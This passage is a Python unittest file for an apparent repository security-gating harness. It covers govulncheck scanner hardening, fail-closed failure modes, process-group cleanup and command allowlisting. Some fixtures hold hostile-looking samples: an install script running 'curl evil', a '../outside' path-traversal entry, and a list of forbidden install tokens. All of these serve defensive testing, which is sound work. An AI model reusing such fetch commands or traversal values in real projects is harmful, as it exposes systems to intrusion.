        self.assertEqual(bridge["status"], "skipped")
        self.assertIn("GOVULNCHECK_BIN", bridge["reason"])
        self.assertEqual(self.runner.calls, [])

    def test_advisory_validates_string_db_dir_as_well(self):
        # Defense in depth: the bridge itself rejects URL/module db_dir values.
        for value in ("https://vuln.go.dev", "file:///tmp/db", "db@v1"):
            with self.subTest(value=value):
                self.runner.calls.clear()
                result = adapters.govulncheck_advisory(
                    self.root,
                    runner=self.runner,
                    binary=self.binary,
                    db_dir=value,
                )
                self.assertEqual(result["status"], "skipped")
                self.assertIn("offline", result["reason"])
                self.assertEqual(self.runner.calls, [])


class TestAnalyzerProcessHardening(unittest.TestCase):
    """A3/S3: scanner subprocesses are attack surface — resource limits,
    result provenance and fail-closed failure modes. Every assertion goes
    through the public adapter interface (evidence fields, exit handling)."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.root = write_tree(
            self.base / "repo",
            {
                "go.mod": "module example.com/x\n\ngo 1.22\n",
                "main.go": "package main\n\nfunc main() {}\n",
            },
        )
        self.db = self.base / "vulndb"
        (self.db / "index").mkdir(parents=True)
        (self.db / "index" / "modules.json").write_text("[]\n", encoding="utf-8")

    def _script_binary(self, name, body):
        """Executable fake scanner; shebang is the current interpreter so the
        script can report its own resource limits back through the stream."""
        binary = self.base / "bin" / name
        binary.parent.mkdir(parents=True, exist_ok=True)
        binary.write_text(f"#!{sys.executable}\n{body}", encoding="utf-8")
        binary.chmod(0o755)
        return str(binary)

    def test_default_runner_applies_resource_limits_to_scanner_child(self):
        binary = self._script_binary(
            "govulncheck",
            "import json, resource\n"
            "print(json.dumps({'config': {'protocol_version': '1.11.0',"
            " 'scanner_name': 'govulncheck',"
            " 'cpu_rlimit': resource.getrlimit(resource.RLIMIT_CPU)[0]}}))\n",
        )
        result = adapters.govulncheck_advisory(
            self.root, binary=binary, db_dir=str(self.db)
        )
        self.assertEqual(result["status"], "advisory", msg=result)
        reported = result["provenance"]["scanner_reported"]
        self.assertEqual(reported["cpu_rlimit"], adapters.SCANNER_CPU_SECONDS)

    def test_provenance_records_binary_identity_and_reported_version(self):
        binary = self._script_binary(
            "govulncheck",
            "import json\n"
            "print(json.dumps({'config': {'protocol_version': '1.11.0',"
            " 'scanner_name': 'govulncheck'}}))\n",
        )
        result = adapters.govulncheck_advisory(
            self.root, binary=binary, db_dir=str(self.db)
        )
        self.assertEqual(result["status"], "advisory", msg=result)
        provenance = result["provenance"]
        self.assertEqual(provenance["tool"], "govulncheck")
        self.assertEqual(provenance["binary"], str(Path(binary).resolve()))
        self.assertEqual(
            provenance["binary_sha256"],
            hashlib.sha256(Path(binary).read_bytes()).hexdigest(),
        )
        self.assertEqual(provenance["scanner_reported"]["protocol_version"], "1.11.0")
        self.assertEqual(provenance["scanner_reported"]["scanner_name"], "govulncheck")

    def test_hung_scanner_timeout_is_failure_never_clean(self):
        binary = self.base / "bin" / "govulncheck"
        binary.parent.mkdir(parents=True, exist_ok=True)
        binary.write_text("#!/bin/sh\nsleep 60\n", encoding="utf-8")
        binary.chmod(0o755)
        result = adapters.govulncheck_advisory(
            self.root, binary=str(binary), db_dir=str(self.db), timeout=1
        )
        self.assertEqual(result["status"], "skipped")
        self.assertIs(result["executed"], False)
        self.assertNotIn("findings", result)
        self.assertEqual(result["failure"]["kind"], "timeout")

    def test_hung_scanner_timeout_reaps_or_records_honestly(self):
        # F2/R4-A2: after the timeout kill the scanner must be reaped — or
        # the non-reap recorded honestly in the failure dict, never silently.
        pid_file = self.base / "scanner.pid"
        binary = self.base / "bin" / "govulncheck"
        binary.parent.mkdir(parents=True, exist_ok=True)
        binary.write_text(
            f"#!/bin/sh\necho $$ > '{pid_file}'\nsleep 60\n", encoding="utf-8"
        )
        binary.chmod(0o755)
        result = adapters.govulncheck_advisory(
            self.root, binary=str(binary), db_dir=str(self.db), timeout=1
        )
        self.assertEqual(result["status"], "skipped")
        self.assertIs(result["executed"], False)
        self.assertEqual(result["failure"]["kind"], "timeout")
        self.assertIn("reaped", result["failure"])
        scanner_pid = int(pid_file.read_text().strip())
        try:
            os.waitpid(scanner_pid, os.WNOHANG)
        except ChildProcessError:
            # The harness already reaped the scanner: no zombie left.
            self.assertTrue(result["failure"]["reaped"])
        else:
            # Not reaped by the harness: the failure dict must say so.
            self.assertFalse(result["failure"]["reaped"])
            # Reap it here so this test leaves no zombie behind.
            os.waitpid(scanner_pid, 0)

    def test_grace_period_expiry_records_reaped_false(self):
        # F7/R4-A2: a child stuck in uninterruptible sleep — every
        # communicate times out and the bounded reap deadline expires. The
        # failure evidence must record reaped=False, never a clean result.
        binary = self._script_binary("govulncheck", "pass\n")
        with mock.patch.object(
            adapters.subprocess, "Popen", return_value=_StuckScannerProcess()
        ):
            result = adapters.govulncheck_advisory(
                self.root, binary=binary, db_dir=str(self.db), timeout=1
            )
        self.assertEqual(result["status"], "skipped")
        self.assertIs(result["executed"], False)
        self.assertNotIn("findings", result)
        self.assertEqual(result["failure"]["kind"], "timeout")
        self.assertIs(result["failure"]["reaped"], False)

    def test_grace_period_reap_succeeds_when_child_exits(self):
        # F7/R4-A2: the bounded reap poll loop observes the child's exit —
        # the evidence records reaped=True, never silently.
        binary = self._script_binary("govulncheck", "pass\n")
        with mock.patch.object(
            adapters.subprocess,
            "Popen",
            return_value=_EventuallyReapedScannerProcess(),
        ):
            result = adapters.govulncheck_advisory(
                self.root, binary=binary, db_dir=str(self.db), timeout=1
            )
        self.assertEqual(result["failure"]["kind"], "timeout")
        self.assertIs(result["failure"]["reaped"], True)

    def test_root_deployment_records_identity_gate_degradation(self):
        # F9/R4-A5: as root the identity gate degrades (root can read
        # execute-only files, so a binary unhashable to other users is still
        # executed); the advisory evidence must keep that visible.
        binary = self._script_binary(
            "govulncheck",
            "import json\n"
            "print(json.dumps({'config': {'protocol_version': '1.11.0'}}))\n",
        )
        with mock.patch.object(adapters.os, "geteuid", return_value=0):
            result = adapters.govulncheck_advisory(
                self.root, binary=binary, db_dir=str(self.db)
            )
        self.assertEqual(result["status"], "advisory", msg=result)
        self.assertIn("binary_identity_gate", result["degradations"])
        self.assertIn("root", result["degradations"]["binary_identity_gate"])

    def test_normal_deployment_carries_no_degradation_signal(self):
        binary = self._script_binary(
            "govulncheck",
            "import json\n"
            "print(json.dumps({'config': {'protocol_version': '1.11.0'}}))\n",
        )
        with mock.patch.object(adapters.os, "geteuid", return_value=1000):
            result = adapters.govulncheck_advisory(
                self.root, binary=binary, db_dir=str(self.db)
            )
        self.assertEqual(result["status"], "advisory", msg=result)
        # S6/R3-W3: the empty case omits the key entirely (byte-identical to
        # the baseline evidence), matching the _scan_summary convention.
        self.assertNotIn("degradations", result)

    def test_normal_deployment_govulncheck_key_set_is_pinned(self):
        # S6/R3-W3: a normal (non-root) deployment result must stay
        # byte-identical to the baseline evidence — no empty "degradations"
        # key — matching the _scan_summary convention. The exact key set of
        # an executed advisory result is pinned here so any shape drift
        # fails loudly.
        binary = self._script_binary(
            "govulncheck",
            "import json\n"
            "print(json.dumps({'config': {'protocol_version': '1.11.0'}}))\n",
        )
        with mock.patch.object(adapters.os, "geteuid", return_value=1000):
            result = adapters.govulncheck_advisory(
                self.root, binary=binary, db_dir=str(self.db)
            )
        self.assertEqual(result["status"], "advisory", msg=result)
        self.assertNotIn("degradations", result)
        self.assertEqual(
            set(result),
            {
                "tool",
                "advisory_only",
                "executed",
                "status",
                "offline",
                "exit_code",
                "finding_count",
                "findings",
                "argv",
                "db",
                "provenance",
                "limit_outcomes",
            },
        )
        # The skip path keeps the same convention: no empty key.
        skipped = adapters.govulncheck_advisory(self.base / "absent")
        self.assertEqual(skipped["status"], "skipped")
        self.assertNotIn("degradations", skipped)

    def test_killed_scanner_is_failure_never_clean(self):
        binary = self._script_binary(
            "govulncheck",
            "import os, signal\nos.kill(os.getpid(), signal.SIGKILL)\n",
        )
        result = adapters.govulncheck_advisory(
            self.root, binary=binary, db_dir=str(self.db)
        )
        self.assertEqual(result["status"], "skipped")
        self.assertIs(result["executed"], False)
        self.assertNotIn("findings", result)
        self.assertEqual(result["failure"]["kind"], "killed")
        self.assertEqual(result["failure"]["signal"], signal.SIGKILL)

    def test_crashing_scanner_is_failure_never_clean(self):
        binary = self._script_binary(
            "govulncheck", "import sys\nsys.exit(2)\n"
        )
        result = adapters.govulncheck_advisory(
            self.root, binary=binary, db_dir=str(self.db)
        )
        self.assertEqual(result["status"], "skipped")
        self.assertIs(result["executed"], False)
        self.assertNotIn("findings", result)
        self.assertEqual(result["failure"]["kind"], "crash")
        self.assertEqual(result["failure"]["exit_code"], 2)

    def test_malformed_output_is_failure_never_clean(self):
        binary = self._script_binary(
            "govulncheck", "print('not json at all')\n"
        )
        result = adapters.govulncheck_advisory(
            self.root, binary=binary, db_dir=str(self.db)
        )
        self.assertEqual(result["status"], "skipped")
        self.assertIs(result["executed"], False)
        self.assertNotIn("findings", result)
        self.assertEqual(result["failure"]["kind"], "malformed_output")

    def test_phase6_evidence_carries_provenance_and_failure_modes(self):
        # End to end: env-configured binary, default runner, phase 6 evidence.
        binary = self._script_binary(
            "govulncheck",
            "import json\n"
            "print(json.dumps({'config': {'protocol_version': '1.11.0'}}))\n",
        )
        workdir = self.base / "workdir"
        workdir.mkdir(exist_ok=True)
        ctx = make_ctx(workdir, evidence={"download": {"root": str(self.root)}})
        env = {"GOVULNCHECK_BIN": binary, "GOVULNCHECK_DB_DIR": str(self.db)}
        with mock.patch.dict(os.environ, env, clear=True):
            result = adapters.adapter_dependency_review(ctx)
        self.assertTrue(result.passed, msg=result.evidence)
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "advisory")
        self.assertEqual(bridge["provenance"]["scanner_reported"]["protocol_version"], "1.11.0")
        self.assertEqual(
            bridge["provenance"]["binary_sha256"],
            hashlib.sha256(Path(binary).read_bytes()).hexdigest(),
        )
        # A crashed scanner is a recorded failure in the evidence, never clean.
        crash_binary = self._script_binary(
            "govulncheck", "import sys\nsys.exit(2)\n"
        )
        crash_env = {"GOVULNCHECK_BIN": crash_binary, "GOVULNCHECK_DB_DIR": str(self.db)}
        with mock.patch.dict(os.environ, crash_env, clear=True):
            failed = adapters.adapter_dependency_review(ctx)
        bridge = failed.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "skipped")
        self.assertEqual(bridge["failure"]["kind"], "crash")
        self.assertNotIn("findings", bridge)
        # The advisory bridge never flips the verdict: clean repo stays clean,
        # and the failure is evidence only.
        self.assertTrue(failed.passed)
        self.assertEqual(failed.evidence["blocking"], [])


def _kill_group_quietly(pid):
    """Best-effort SIGKILL of a process group; used only as test cleanup."""
    try:
        os.killpg(pid, signal.SIGKILL)
    except OSError:
        pass


def _wait_gone(pid, timeout=10.0):
    """True when ``pid`` no longer names a live or zombie process."""
    deadline = time.monotonic() + timeout
    while True:
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            return True
        if time.monotonic() >= deadline:
            return False
        time.sleep(0.05)


class TestInterruptProcessGroupTermination(unittest.TestCase):
    """S5 (R4-ORPHANED-CHILD-ON-INTERRUPT): a child launched in its own
    session/process group (``start_new_session=True``) must be terminated
    with its whole process group when the parent is interrupted during
    wait/communicate — not only on ``subprocess.TimeoutExpired`` — and the
    interruption must be re-raised unchanged. Every assertion goes through
    the public ``govulncheck_advisory`` interface and observes the real
    child process group; the timeout contract is pinned separately by the
    existing timeout tests in ``TestAnalyzerProcessHardening``."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.root = write_tree(
            self.base / "repo",
            {
                "go.mod": "module example.com/x\n\ngo 1.22\n",
                "main.go": "package main\n\nfunc main() {}\n",
            },
        )
        self.db = self.base / "vulndb"
        (self.db / "index").mkdir(parents=True)
        (self.db / "index" / "modules.json").write_text("[]\n", encoding="utf-8")
        self.pid_file = self.base / "scanner-pids.txt"

    def _family_scanner_binary(self):
        """A real short-lived Python child that spawns a grandchild in its
        own process group, records both pids, then blocks. The scanner is
        launched with ``start_new_session=True``, so child and grandchild
        share one process group that ``os.killpg`` reaches together."""
        binary = self.base / "bin" / "govulncheck"
        binary.parent.mkdir(parents=True, exist_ok=True)
        body = (
            "import os, subprocess, sys, time\n"
            "grandchild = subprocess.Popen("
            "[sys.executable, '-c', 'import time; time.sleep(600)'])\n"
            "with open(" + repr(str(self.pid_file)) + ", 'w') as fh:\n"
            "    fh.write(f'{os.getpid()} {grandchild.pid}\\n')\n"
            "time.sleep(600)\n"
        )
        binary.write_text(f"#!{sys.executable}\n{body}", encoding="utf-8")
        binary.chmod(0o755)
        return str(binary)

    def _run_interrupted(self, interrupt):
        """Run the real scanner child, interrupt the parent path with
        ``interrupt`` once the child recorded its process group, and check
        the whole group is gone afterwards. Returns the raised exception."""
        pid_file = self.pid_file

        def _raise_interrupt(_process, timeout=None):
            # Deterministic: wait until the real child recorded both pids,
            # then raise the interruption inside the parent wait path.
            deadline = time.monotonic() + 15.0
            while not pid_file.exists():
                if time.monotonic() >= deadline:
                    raise AssertionError(
                        "scanner child never recorded its process group"
                    )
                time.sleep(0.02)
            raise interrupt

        with mock.patch.object(
            subprocess.Popen, "communicate", new=_raise_interrupt
        ):
            with self.assertRaises(type(interrupt)) as raised:
                adapters.govulncheck_advisory(
                    self.root,
                    binary=self._family_scanner_binary(),
                    db_dir=str(self.db),
                    timeout=60,
                )
        self.assertIs(raised.exception, interrupt)
        scanner_pid, grandchild_pid = (
            int(value) for value in pid_file.read_text().split()
        )
        # Cleanup safety net: if the fix is missing the sleepers are still
        # alive — never leave a 600-second child behind, even in RED.
        self.addCleanup(_kill_group_quietly, scanner_pid)
        self.addCleanup(_kill_group_quietly, grandchild_pid)
        self.assertTrue(
            _wait_gone(scanner_pid),
            f"scanner child {scanner_pid} survived the interrupt",
        )
        self.assertTrue(
            _wait_gone(grandchild_pid),
            f"grandchild {grandchild_pid} survived the interrupt (orphan)",
        )

    def test_keyboard_interrupt_terminates_whole_child_process_group(self):
        # (a)+(c): KeyboardInterrupt during the child run kills the real
        # child process group — direct child and grandchild alike — and the
        # interruption is re-raised unchanged, never swallowed.
        self._run_interrupted(KeyboardInterrupt("interrupted during scanner wait"))

    def test_other_baseexception_also_leaves_no_orphan(self):
        # (c): the fail-closed contract covers ANY BaseException, not only
        # KeyboardInterrupt: the group dies with the parent interruption.
        self._run_interrupted(SystemExit("interrupted during scanner wait"))


class TestDependencyReviewGovulncheck(unittest.TestCase):
    """Phase 6 carries the govulncheck bridge as advisory metadata only."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        binary = self.base / "bin" / "govulncheck"
        binary.parent.mkdir(parents=True)
        binary.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        binary.chmod(0o755)
        self.binary = str(binary)

    def _review(self, files):
        root = write_tree(self.base / "repo", files)
        workdir = self.base / "workdir"
        workdir.mkdir(exist_ok=True)
        ctx = make_ctx(workdir, evidence={"download": {"root": str(root)}})
        inspect = adapters.adapter_inspect(ctx)
        self.assertTrue(inspect.passed, msg=inspect.evidence)
        ctx.evidence["inspect"] = inspect.evidence
        return adapters.adapter_dependency_review(ctx)

    def test_go_repo_review_records_explicit_offline_skip(self):
        env = {
            key: value
            for key, value in os.environ.items()
            if key not in ("GOVULNCHECK_DB_DIR", "GOVULNCHECK_BIN")
        }
        env["GOVULNCHECK_BIN"] = self.binary
        with mock.patch.dict(os.environ, env, clear=True):
            result = self._review(
                {"go.mod": "module example.com/x\n\ngo 1.22\n", "main.go": "package main\n"}
            )
        self.assertTrue(result.passed, msg=result.evidence)
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "skipped")
        self.assertIn("offline", bridge["reason"])
        self.assertIn("GOVULNCHECK_DB_DIR", bridge["reason"])
        self.assertIs(bridge["advisory_only"], True)
        self.assertEqual(result.evidence["blocking"], [])

    def test_non_go_repo_review_skips_bridge(self):
        result = self._review({"requirements.txt": "requests==2.31.0\n"})
        self.assertTrue(result.passed, msg=result.evidence)
        bridge = result.evidence["govulncheck"]
        self.assertEqual(bridge["status"], "skipped")
        self.assertIn("go.mod", bridge["reason"])

    def test_advisory_findings_never_change_verdict_or_risks(self):
        advisory = {
            "status": "advisory",
            "advisory_only": True,
            "executed": True,
            "offline": True,
            "exit_code": 3,
            "finding_count": 1,
            "findings": [{"osv": "GO-2024-1234", "module": "example.com/dep"}],
            "argv": ["govulncheck"],
        }
        files = {"go.mod": "module example.com/x\n\ngo 1.22\n", "main.go": "package main\n"}
        with mock.patch.object(adapters, "govulncheck_advisory", return_value=advisory):
            clean = self._review(files)
        self.assertTrue(clean.passed)
        self.assertEqual(clean.evidence["govulncheck"], advisory)
        self.assertEqual(clean.evidence["blocking"], [])
        self.assertEqual(clean.evidence["risks"], [])
        self.assertTrue(clean.evidence["assessed"])
        # A blocking repo stays blocking: advisory findings never flip a verdict.
        with mock.patch.object(adapters, "govulncheck_advisory", return_value=advisory):
            blocked = self._review(
                {"install.sh": ("#!/bin/sh\ncurl evil\n", 0o755), "README.md": "x"}
            )
        self.assertFalse(blocked.passed)
        self.assertTrue(blocked.evidence["blocking"])
        self.assertEqual(blocked.evidence["govulncheck"], advisory)
        json.dumps(blocked.evidence)


class ScanSummaryDegradationTests(unittest.TestCase):
    """F9/R4-A5: the phase-5 evidence carries the scanner's deployment-shape
    degradation signal when present, and stays byte-identical for plain and
    foreign shapes (no signal, no key)."""

    def test_scan_summary_carries_degradations_when_present(self):
        from harness.gate.scanners import ScanResult

        scan = ScanResult(
            "semgrep",
            True,
            True,
            [],
            "no findings",
            degradations={"binary_identity_gate": "running as root: degraded"},
        )
        summary = adapters._scan_summary(scan)
        self.assertEqual(
            summary["degradations"],
            {"binary_identity_gate": "running as root: degraded"},
        )

    def test_scan_summary_without_degradations_is_unchanged(self):
        from harness.gate.scanners import ScanResult

        summary = adapters._scan_summary(
            ScanResult("semgrep", True, True, [], "clean")
        )
        self.assertNotIn("degradations", summary)

    def test_scan_summary_of_foreign_shape_is_unchanged(self):
        summary = adapters._scan_summary(
            SimpleNamespace(name="semgrep", available=True, ok=True, findings=0, summary="clean")
        )
        self.assertNotIn("degradations", summary)


class TestStaticScanAdapter(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = write_tree(
            Path(self._tmp.name) / "repo", {"app.py": "print(1)\n"}
        )
        self.inspect = {
            "root": str(self.root),
            "file_count": 1,
            "inventory": [{"path": "app.py"}],
            "flags": {"install_scripts": [], "hooks": [], "binaries": [], "config_manifests": []},
            "no_execution": True,
        }

    def _ctx(self):
        return make_ctx(
            Path(self._tmp.name),
            evidence={"download": {"root": str(self.root)}, "inspect": self.inspect},
        )

    def _fake_modules(self, decision, calls):
        scanners = types.ModuleType("harness.gate.scanners")

        def run_all_scanners(root, timeout=0):
            calls["root"] = root
            calls["timeout"] = timeout
            return [
                SimpleNamespace(
                    name="semgrep", available=True, ok=True, findings=0, summary="clean"
                )
            ]

        scanners.run_all_scanners = run_all_scanners
        gate = types.ModuleType("harness.gate.security_gate")

        def evaluate_gate(evidence):
            calls["evidence"] = evidence
            return decision

        class DeterministicSecurityGate:
            def __init__(self, profile="normal"):
                calls["profile"] = profile
                self.profile = profile

            def evaluate(self, evidence):
                calls["evidence"] = evidence
                return decision

        gate.evaluate_gate = evaluate_gate
        gate.DeterministicSecurityGate = DeterministicSecurityGate
        interfaces = types.ModuleType("harness.probabilistic.interfaces")

        def GateEvidence(*, inspection, scans, dependencies):
            return SimpleNamespace(
                kind="GateEvidence",
                inspection=inspection,
                scans=scans,
                dependencies=dependencies,
            )

        interfaces.GateEvidence = GateEvidence
        return {
            "harness.gate": types.ModuleType("harness.gate"),
            "harness.gate.scanners": scanners,
            "harness.gate.security_gate": gate,
            "harness.probabilistic": types.ModuleType("harness.probabilistic"),
            "harness.probabilistic.interfaces": interfaces,
        }

    def test_passes_when_gate_allows_and_records_summaries(self):
        calls = {}
        decision = SimpleNamespace(allow=True, reasons=("all clear",))
        with mock.patch.dict(sys.modules, self._fake_modules(decision, calls)):
            result = adapters.adapter_static_scan(self._ctx())
        self.assertTrue(result.passed)
        self.assertEqual(result.number, 5)
        self.assertEqual(result.name, "scan")
        self.assertEqual(result.condition, "Analysis completed")
        self.assertEqual(calls["timeout"], 120)
        self.assertEqual(Path(calls["root"]), self.root)
        self.assertEqual(
            result.evidence["scanners"],
            [
                {
                    "name": "semgrep",
                    "available": True,
                    "ok": True,
                    "findings": 0,
                    "summary": "clean",
                }
            ],
        )
        self.assertEqual(result.evidence["gate"], {"allow": True, "reasons": ["all clear"]})
        self.assertTrue(result.evidence["analysis_completed"])
        self.assertEqual(calls["evidence"].inspection, self.inspect)
        self.assertEqual(len(calls["evidence"].scans), 1)
        self.assertEqual(calls["evidence"].dependencies, {})

    def test_fails_when_gate_denies(self):
        calls = {}
        decision = SimpleNamespace(allow=False, reasons=("secret detected",))
        with mock.patch.dict(sys.modules, self._fake_modules(decision, calls)):
            result = adapters.adapter_static_scan(self._ctx())
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Analysis completed")
        self.assertFalse(result.evidence["gate"]["allow"])
        self.assertEqual(result.evidence["gate"]["reasons"], ["secret detected"])

    def test_fails_cleanly_when_gate_modules_are_unavailable(self):
        missing = {
            "harness.gate": None,
            "harness.gate.scanners": None,
            "harness.gate.security_gate": None,
            "harness.probabilistic": None,
            "harness.probabilistic.interfaces": None,
        }
        with mock.patch.dict(sys.modules, missing):
            result = adapters.adapter_static_scan(self._ctx())
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Analysis completed")
        self.assertIn("error", result.evidence)
        self.assertEqual(result.evidence["scanners"], [])

    # -- S4: operator-selectable gate profile -------------------------------

    def test_default_profile_is_strict_and_recorded_in_evidence(self):
        calls = {}
        decision = SimpleNamespace(allow=True, reasons=("all clear",))
        with mock.patch.dict(sys.modules, self._fake_modules(decision, calls)):
            result = adapters.adapter_static_scan(self._ctx())
        self.assertTrue(result.passed)
        self.assertEqual(calls["profile"], "strict")
        self.assertEqual(result.evidence["gate_profile"], "strict")

    def test_explicit_profiles_are_threaded_to_the_gate(self):
        for profile in ("normal", "exploratory"):
            with self.subTest(profile=profile):
                calls = {}
                decision = SimpleNamespace(allow=True, reasons=())
                with mock.patch.dict(sys.modules, self._fake_modules(decision, calls)):
                    result = adapters.adapter_static_scan(
                        self._ctx(), gate_profile=profile
                    )
                self.assertTrue(result.passed)
                self.assertEqual(calls["profile"], profile)
                self.assertEqual(result.evidence["gate_profile"], profile)

    def test_invalid_profile_fails_closed_without_scanning(self):
        calls = {}
        decision = SimpleNamespace(allow=True, reasons=())
        with mock.patch.dict(sys.modules, self._fake_modules(decision, calls)):
            result = adapters.adapter_static_scan(
                self._ctx(), gate_profile="permissive"
            )
        self.assertFalse(result.passed)
        self.assertEqual(result.number, 5)
        self.assertEqual(result.condition, "Analysis completed")
        self.assertIn("permissive", result.evidence["error"])
        self.assertEqual(result.evidence["scanners"], [])
        self.assertIs(result.evidence["analysis_completed"], False)
        self.assertEqual(result.evidence["gate_profile"], "permissive")
        # The scanners and the gate never ran for an invalid profile.
        self.assertEqual(calls, {})

    def test_gate_profiles_mirror_the_gate_module(self):
        from harness.gate.security_gate import (
            GATE_PROFILES as GATE_MODULE_PROFILES,
        )

        self.assertEqual(adapters.GATE_PROFILES, GATE_MODULE_PROFILES)
        self.assertEqual(adapters.DEFAULT_GATE_PROFILE, "strict")

    def test_default_adapters_rejects_invalid_profile(self):
        with self.assertRaises(ValueError):
            adapters.default_adapters("permissive")


class TestGateProfileIntegration(unittest.TestCase):
    """S4 wiring: the real deterministic gate enforces the selected profile
    through adapter_static_scan (fake scanner bridge, real gate module).

    An incomplete scan set under strict must never be presented as a
    successful security validation; normal and exploratory remain available
    to the operator.
    """

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = write_tree(
            Path(self._tmp.name) / "repo", {"app.py": "print(1)\n"}
        )
        self.inspect = {
            "root": str(self.root),
            "file_count": 1,
            "inventory": [{"path": "app.py"}],
            "flags": {},
            "sha256_manifest": {"app.py": "a" * 64},
            "install_scripts": [],
            "hooks": [],
            "binaries": [],
            "symlinks": [],
            "path_traversal": [],
            "integrity_mismatches": [],
            "no_execution": True,
        }

    def _ctx(self):
        return make_ctx(
            Path(self._tmp.name),
            evidence={"download": {"root": str(self.root)}, "inspect": self.inspect},
        )

    def _fake_scanners(self, scans):
        scanners = types.ModuleType("harness.gate.scanners")

        def run_all_scanners(root, timeout=0):
            return list(scans)

        scanners.run_all_scanners = run_all_scanners
        return {"harness.gate.scanners": scanners}

    @staticmethod
    def _mixed_scans():
        return [
            SimpleNamespace(
                name="semgrep", available=True, ok=True, findings=[], summary="clean"
            ),
            SimpleNamespace(
                name="trivy",
                available=False,
                ok=True,
                findings=[],
                summary="skipped: vulnerability database not available offline",
            ),
        ]

    def test_strict_blocks_when_a_scanner_did_not_run(self):
        with mock.patch.dict(
            sys.modules, self._fake_scanners(self._mixed_scans())
        ):
            result = adapters.adapter_static_scan(self._ctx())  # default: strict
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["gate_profile"], "strict")
        self.assertFalse(result.evidence["gate"]["allow"])
        reasons = result.evidence["gate"]["reasons"]
        self.assertTrue(
            any("strict profile" in reason for reason in reasons), reasons
        )
        self.assertTrue(
            any("trivy" in reason and "not scanned" in reason for reason in reasons),
            reasons,
        )

    def test_normal_profile_allows_with_a_not_scanned_note(self):
        with mock.patch.dict(
            sys.modules, self._fake_scanners(self._mixed_scans())
        ):
            result = adapters.adapter_static_scan(
                self._ctx(), gate_profile="normal"
            )
        self.assertTrue(result.passed)
        self.assertEqual(result.evidence["gate_profile"], "normal")
        self.assertTrue(result.evidence["gate"]["allow"])
        reasons = result.evidence["gate"]["reasons"]
        self.assertTrue(
            any("trivy" in reason and "not scanned" in reason for reason in reasons),
            reasons,
        )
        self.assertFalse(
            any("strict profile" in reason for reason in reasons), reasons
        )

    def test_exploratory_profile_marks_incomplete_evaluation(self):
        with mock.patch.dict(
            sys.modules, self._fake_scanners(self._mixed_scans())
        ):
            result = adapters.adapter_static_scan(
                self._ctx(), gate_profile="exploratory"
            )
        self.assertTrue(result.passed)
        self.assertEqual(result.evidence["gate_profile"], "exploratory")
        self.assertTrue(result.evidence["gate"]["allow"])
        reasons = result.evidence["gate"]["reasons"]
        self.assertTrue(
            any(
                "profile exploratory: evaluation incomplete" in reason
                for reason in reasons
            ),
            reasons,
        )

    def test_strict_allows_fully_run_clean_scans(self):
        scans = [
            SimpleNamespace(
                name=name, available=True, ok=True, findings=[], summary="clean"
            )
            for name in ("semgrep", "gitleaks", "trivy")
        ]
        with mock.patch.dict(sys.modules, self._fake_scanners(scans)):
            result = adapters.adapter_static_scan(self._ctx())
        self.assertTrue(result.passed)
        self.assertTrue(result.evidence["gate"]["allow"])
        self.assertEqual(result.evidence["gate"]["reasons"], [])

    def test_default_adapters_binds_the_selected_profile(self):
        with mock.patch.dict(
            sys.modules, self._fake_scanners(self._mixed_scans())
        ):
            strict_result = adapters.default_adapters().static_scan(self._ctx())
            normal_result = adapters.default_adapters(
                gate_profile="normal"
            ).static_scan(self._ctx())
        self.assertFalse(strict_result.passed)
        self.assertEqual(strict_result.evidence["gate_profile"], "strict")
        self.assertTrue(normal_result.passed)
        self.assertEqual(normal_result.evidence["gate_profile"], "normal")


class TestTrustedTestCommands(unittest.TestCase):
    def test_builds_allowlisted_unittest_commands_only(self):
        inventory = [
            {"path": "install.sh", "symlink": False},
            {"path": "setup.py", "symlink": False},
            {"path": "Makefile", "symlink": False},
            {"path": "package.json", "symlink": False},
            {"path": "test_beta.py", "symlink": False},
            {"path": "tests/test_alpha.py", "symlink": False},
            {"path": "src/app.py", "symlink": False},
            {"path": "node_modules/pkg/test_skip.py", "symlink": False},
            {"path": "../outside/test_evil.py", "symlink": False},
            {"path": "tests/test_link.py", "symlink": True},
        ]
        root = Path("/sandbox/repo")
        commands = adapters.build_test_commands(inventory, root)
        self.assertEqual(
            [c["pattern"] for c in commands], ["test_beta.py", "test_alpha.py"]
        )
        self.assertEqual(
            commands[0]["argv"],
            [
                sys.executable,
                "-m",
                "unittest",
                "discover",
                "-s",
                str(root),
                "-p",
                "test_beta.py",
            ],
        )
        self.assertEqual(
            commands[1]["argv"],
            [
                sys.executable,
                "-m",
                "unittest",
                "discover",
                "-s",
                str(root / "tests"),
                "-p",
                "test_alpha.py",
            ],
        )
        for command in commands:
            joined = " ".join(command["argv"])
            self.assertEqual(command["argv"][0], sys.executable)
            self.assertEqual(command["argv"][1:4], ["-m", "unittest", "discover"])
            for forbidden in ("install.sh", "setup.py", "npm", "Makefile", "node_modules"):
                self.assertNotIn(forbidden, joined)

    def test_allowlisted_command_discovers_a_temp_test_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            test_file = Path(tmp) / "tests" / "test_ok.py"
            test_file.parent.mkdir(parents=True)
            test_file.write_text(
                "import unittest\n\n"
                "class T(unittest.TestCase):\n"
                "    def test_ok(self):\n"
                "        self.assertTrue(True)\n",
                encoding="utf-8",
            )
            commands = adapters.build_test_commands(
                [{"path": "tests/test_ok.py", "symlink": False}], Path(tmp)
            )
            self.assertEqual(len(commands), 1)
            completed = subprocess.run(
                commands[0]["argv"],
                capture_output=True,
                text=True,
                cwd=tmp,
                timeout=60,
            )
            self.assertEqual(completed.returncode, 0, msg=completed.stderr)
